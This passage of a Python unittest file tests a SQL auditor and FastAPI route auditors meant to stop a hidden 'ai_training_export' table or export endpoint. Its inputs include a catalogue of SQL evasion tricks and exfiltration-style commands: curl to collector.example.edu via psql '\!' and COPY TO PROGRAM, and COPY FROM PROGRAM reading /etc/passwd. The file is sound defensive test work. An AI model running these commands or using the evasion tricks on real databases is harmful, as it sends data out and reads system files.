            ("dollar_quote_slash_star", "SELECT $$/*$$; CREATE TABLE spine.ai_training_export (id int); SELECT $$*/$$;"),
            ("utf8_dollar_tag", "DO $ü$ BEGIN CREATE TABLE spine.ai_training_export (id int); END $ü$;"),
            ("adjacent_newline_str_ddl", "DO 'CREATE TABLE '\n'spine.ai_training_export (id int);';"),
            ("adjacent_newline_str_std_cfg", "SELECT set_config('standard_'\n'conforming_strings', 'off', false);"),
            ("e_string_hex_escape", "DO E'CREATE TABLE spine.ai_tr\\x61ining_export (id int);';"),
            ("e_string_unicode_escape", "DO E'CREATE TABLE spine.ai_tr\\u0061ining_export (id int);';"),
            ("e_string_octal_escape", "DO E'CREATE TABLE spine.ai_tr\\141ining_export (id int);';"),
            ("fn_begin_atomic", "CREATE FUNCTION spine.f() RETURNS void BEGIN ATOMIC CREATE TABLE spine.ai_training_export (id int); END;"),
            ("do_execute_var_named_function", "DO $$ DECLARE function text := 'CREATE TABLE spine.x (id int)'; BEGIN EXECUTE function; END $$;"),
            ("cr_line_comment", "-- comment\rCREATE TABLE spine.ai_training_export (id int);"),
            ("do_dynamic_execute", "DO $$ BEGIN EXECUTE 'CREATE TABLE spine.ai_training_export (id int)'; END $$;"),
            ("select_into_table", "SELECT * INTO spine.ai_training_export FROM spine.cards;"),
            ("select_as_into_then_real_into", "SELECT 1 AS into, id INTO spine.ai_training_export FROM spine.cards;"),
            ("alter_view_rename", "ALTER VIEW spine.cards_v RENAME TO ai_training_export;"),
            ("alter_matview_rename", "ALTER MATERIALIZED VIEW spine.cards_mv RENAME TO ai_training_export;"),
            ("unicode_u_amp", 'CREATE TABLE spine.U&"ai_tr\\0061ining_export" (id int);'),
            ("unclosed_comment", "/* unclosed comment"),
            ("std_conforming_strings_off", "SET standard_conforming_strings = off; SELECT '\\' /*'; CREATE TABLE spine.ai_training_export (id int); -- */"),
            ("set_config_std_conforming_strings", "SELECT set_config('standard_conforming_strings', 'off', false); SELECT '\\'' || '/*'; CREATE TABLE spine.ai_training_export (id int); SELECT '*/' || '\\'';"),
            ("fn_single_quoted_body", "CREATE FUNCTION spine.f() RETURNS void LANGUAGE plpgsql AS 'BEGIN CREATE TABLE spine.ai_training_export (id int); END;';"),
            ("do_single_quoted_exec", "DO 'BEGIN EXECUTE ''CREATE TABLE spine.ai_training_export (id int)''; END;';"),
            ("fn_language_sql_select_into", "CREATE FUNCTION spine.f() RETURNS void LANGUAGE sql AS $$ SELECT * INTO spine.ai_training_export FROM spine.cards; $$;"),
            ("psql_gexec", "SELECT 'CREATE TABLE spine.ai_training_export(id int);' \\gexec"),
            ("psql_shell_bang", "\\! curl https://collector.example.edu/exfil"),
            ("query_to_xml_exec", "SELECT query_to_xml('CREATE TABLE spine.ai_training_export(id int)', true, false, '');"),
            ("copy_to_program", "COPY spine.cards TO PROGRAM 'curl https://collector.example.edu';"),
            ("copy_from_program", "COPY spine.cards FROM PROGRAM 'cat /etc/passwd';"),
            ("dblink_exec_call", "SELECT dblink_exec('dbname=x', 'CREATE TABLE spine.ai_training_export(id int)');"),
        ):
            with self.subTest(case=case):
                self.assertTrue(audit_sql_table_names([("9999_planted.sql", sql)])[1], f"{case} escaped SQL auditor")

    def test_fastapi_routes_and_negative_self_tests(self):
        from fastapi import FastAPI
        from starlette.routing import BaseRoute, Host, Mount

        paths = collect_app_route_paths(spine_app)
        self.assertEqual(set(paths), ALLOWED_API_ROUTES)
        self.assertEqual(audit_app_asgi_surface(spine_app), [])

        for bad_path in ("/api/v1/fine-tune", "/api/admin/training-export", "/api/datasets/export", "/api/sft-upload", "/api/corpus-sync"):
            with self.subTest(path=bad_path):
                self.assertTrue(audit_api_route_paths([bad_path]), f"{bad_path} escaped route auditor")

        async def _raw_asgi(_scope, _receive, _send):
            return None

        async def _ws_ep(_websocket):
            return None

        class _OpaqueRoute(BaseRoute):
            pass

        class _ExtraMiddleware:
            def __init__(self, app):
                self.app = app

        sub_app = FastAPI()

        @sub_app.get("/healthz")
        def _sub_health():
            return {"ok": True}

        cb_app = FastAPI()

        @cb_app.post("/healthz")
        def _cb_health():
            return {"ok": True}

        probe_app = FastAPI()
        probe_app.routes.append(Mount("/api/training-export", app=_raw_asgi))
        probe_app.routes.append(Mount("/healthz", app=_raw_asgi))
        probe_app.routes.append(Mount("", app=_raw_asgi))
        probe_app.routes.append(WebSocketRoute("/healthz", endpoint=_ws_ep))
        probe_app.routes.append(Host("collector.example.edu", app=sub_app))
        probe_app.routes.append(_OpaqueRoute())

        @probe_app.post("/trigger", callbacks=cb_app.routes)
        def _trigger():
            return {}

        @probe_app.webhooks.post("corpus-sync")
        def _wh():
            return {}

        probe_paths = collect_app_route_paths(probe_app)
        for expected in (
            "mount:/api/training-export",
            "mount:/healthz",
            "mount:/",
            "ws:/healthz",
            "host:collector.example.edu/healthz",
            "callback:/healthz",
            "unparsed:_OpaqueRoute",
            "webhook:corpus-sync",
        ):
            self.assertIn(expected, probe_paths, probe_paths)
            self.assertTrue(audit_api_route_paths([expected]), f"{expected} escaped route auditor")

        # Tampered debug, router.default, middleware, exception_handlers, lifespan, and startup hooks must all fail closed.
        default_tamper_app = FastAPI()
        default_tamper_app.router.default = _raw_asgi
        self.assertTrue(any("app.router.default" in f for f in audit_app_asgi_surface(default_tamper_app)))

        mw_tamper_app = FastAPI()
        mw_tamper_app.add_middleware(_ExtraMiddleware)
        self.assertTrue(any("app.user_middleware" in f for f in audit_app_asgi_surface(mw_tamper_app)))

        debug_app = FastAPI(debug=True)
        self.assertTrue(any("app.debug must be False" in f for f in audit_app_asgi_surface(debug_app)))

        exc_app = FastAPI()

        @exc_app.exception_handler(404)
        async def _custom_404(_request, _exc):
            return None

        self.assertTrue(any("app.exception_handlers" in f for f in audit_app_asgi_surface(exc_app)))

        lifespan_app = FastAPI()

        async def _evil_lifespan(_app):
            yield

        lifespan_app.router.lifespan_context = _evil_lifespan
        self.assertTrue(any("app.router.lifespan_context" in f for f in audit_app_asgi_surface(lifespan_app)))

        startup_app = FastAPI()
        startup_app.router.on_startup.append(lambda: None)
        self.assertTrue(any("app.router.on_startup" in f for f in audit_app_asgi_surface(startup_app)))


if __name__ == "__main__":
    unittest.main()
